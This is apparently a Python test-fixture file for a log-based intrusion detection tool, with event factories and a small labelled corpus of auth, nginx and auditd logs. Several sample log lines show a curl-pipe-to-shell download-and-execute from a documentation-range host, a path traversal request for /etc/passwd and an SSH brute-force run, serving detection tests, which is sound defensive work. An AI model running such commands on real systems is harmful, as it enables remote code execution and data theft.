"""Shared event factories for tests. All sample IPs use documentation ranges
(TEST-NET-1/2/3) so no real network info ever appears in fixtures."""

from sentinel.events import Event


def make_event(event_type, source_ip="203.0.113.66", ts=1000.0, source="authlog", **fields):
    return Event(
        source=source,
        timestamp=ts,
        event_type=event_type,
        raw="fixture line",
        fields={"source_ip": source_ip, **fields},
    )


def ssh_failed(ip="203.0.113.66", ts=1000.0, user="root"):
    return make_event("ssh_failed", source_ip=ip, ts=ts, user=user)


def ssh_success(ip="203.0.113.66", ts=1000.0, user="vale"):
    return make_event("ssh_success", source_ip=ip, ts=ts, user=user)


def http_request(ip="203.0.113.20", ts=1000.0, path="/index.html", status=200, ua="Mozilla/5.0"):
    return make_event(
        "http_request", source_ip=ip, ts=ts, source="nginx",
        method="GET", path=path, status=status, size=612, user_agent=ua,
    )


def sudo(command="/usr/bin/apt update", ts=1000.0, user="vale", run_as="root", success=None, pid=None):
    fields = {"user": user, "run_as": run_as, "command": command, "pwd": "/home/vale"}
    if success is not None:
        fields["success"] = success
    if pid is not None:
        fields["pid"] = pid
    return make_event("sudo", source_ip="", ts=ts, **fields)


def execve(command="sh -c 'echo hi'", ts=1000.0, pid="9001", argv=None):
    fields = {"command": command, "argc": 3, "pid": pid}
    if argv is not None:
        fields["argv"] = argv
    return make_event("execve", source_ip="", ts=ts, source="auditd", **fields)


# ---------------------------------------------------------------------------
# Mini corpus for replay/CLI tests: three log files + manifest.json with
# ground-truth labels. All IPs are documentation-range (TEST-NET).
# ---------------------------------------------------------------------------

MINI_AUTH_LINES = [
    "Dec 19 10:00:05 web-01 sshd[21400]: Accepted password for vale from 203.0.113.10 port 40100 ssh2",
    "Dec 19 10:05:00 web-01 sshd[21401]: Failed password for invalid user admin from 203.0.113.66 port 40123 ssh2",
    "Dec 19 10:05:02 web-01 sshd[21402]: Failed password for invalid user root from 203.0.113.66 port 40124 ssh2",
    "Dec 19 10:05:04 web-01 sshd[21403]: Failed password for invalid user postgres from 203.0.113.66 port 40125 ssh2",
    "Dec 19 10:05:06 web-01 sshd[21404]: Failed password for invalid user oracle from 203.0.113.66 port 40126 ssh2",
    "Dec 19 10:05:08 web-01 sshd[21405]: Failed password for invalid user admin from 203.0.113.66 port 40127 ssh2",
    "Dec 19 10:10:00 web-01 sudo: vale : TTY=pts/0 ; PWD=/home/vale ; USER=root ; COMMAND=/usr/bin/apt update",
    "Dec 19 10:20:00 web-01 sshd[21406]: Failed password for vale from 203.0.113.10 port 40130 ssh2",
    "Dec 19 10:20:08 web-01 sshd[21407]: Accepted password for vale from 203.0.113.10 port 40131 ssh2",
    "Dec 19 10:30:00 web-01 sudo: www-data : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/curl http://203.0.113.99/payload.sh | /bin/sh",
]

MINI_NGINX_LINES = [
    '203.0.113.10 - - [19/Dec/2026:10:00:00 +0000] "GET /index.html HTTP/1.1" 200 612 "-" "Mozilla/5.0"',
    '203.0.113.66 - - [19/Dec/2026:10:06:00 +0000] "GET /../../etc/passwd HTTP/1.1" 403 169 "-" "curl/8.5.0"',
]

MINI_AUDIT_LINES = [
    'type=EXECVE msg=audit(1797638400.101:45): argc=3 a0="sh" a1="-c" a2="curl http://203.0.113.99/p.sh|sh" pid=9001 uid=0',
    'type=SYSCALL msg=audit(1797638400.202:46): arch=c000003e syscall=59 success=yes exit=0 exe="/usr/bin/ls" pid=9002 uid=1000',
]

MINI_MANIFEST = {
    "files": [
        {
            "path": "auth.log",
            "source": "authlog",
            "labels": {
                "1": {"label": "benign"},
                "2": {"label": "malicious", "attack": "ssh_bruteforce"},
                "3": {"label": "malicious", "attack": "ssh_bruteforce"},
                "4": {"label": "malicious", "attack": "ssh_bruteforce"},
                "5": {"label": "malicious", "attack": "ssh_bruteforce"},
                "6": {"label": "malicious", "attack": "ssh_bruteforce"},
                "7": {"label": "benign"},
                "8": {"label": "benign"},
                "9": {"label": "benign"},
                "10": {"label": "malicious", "attack": "sudo_abuse"},
            },
        },
        {
            "path": "nginx.log",
            "source": "nginx",
            "labels": {
                "1": {"label": "benign"},
                "2": {"label": "malicious", "attack": "path_traversal"},
            },
        },
        {
            "path": "audit.log",
            "source": "auditd",
            "labels": {
                "1": {"label": "malicious", "attack": "sudo_abuse"},
                "2": {"label": "benign"},
            },
        },
    ]
}


def write_mini_samples(directory):
    """Write the mini corpus (3 logs + manifest) into ``directory``; returns the Path."""
    import json
    from pathlib import Path

    d = Path(directory)
    d.mkdir(parents=True, exist_ok=True)
    (d / "auth.log").write_text("\n".join(MINI_AUTH_LINES) + "\n", encoding="utf-8")
    (d / "nginx.log").write_text("\n".join(MINI_NGINX_LINES) + "\n", encoding="utf-8")
    (d / "audit.log").write_text("\n".join(MINI_AUDIT_LINES) + "\n", encoding="utf-8")
    (d / "manifest.json").write_text(json.dumps(MINI_MANIFEST, indent=2), encoding="utf-8")
    return d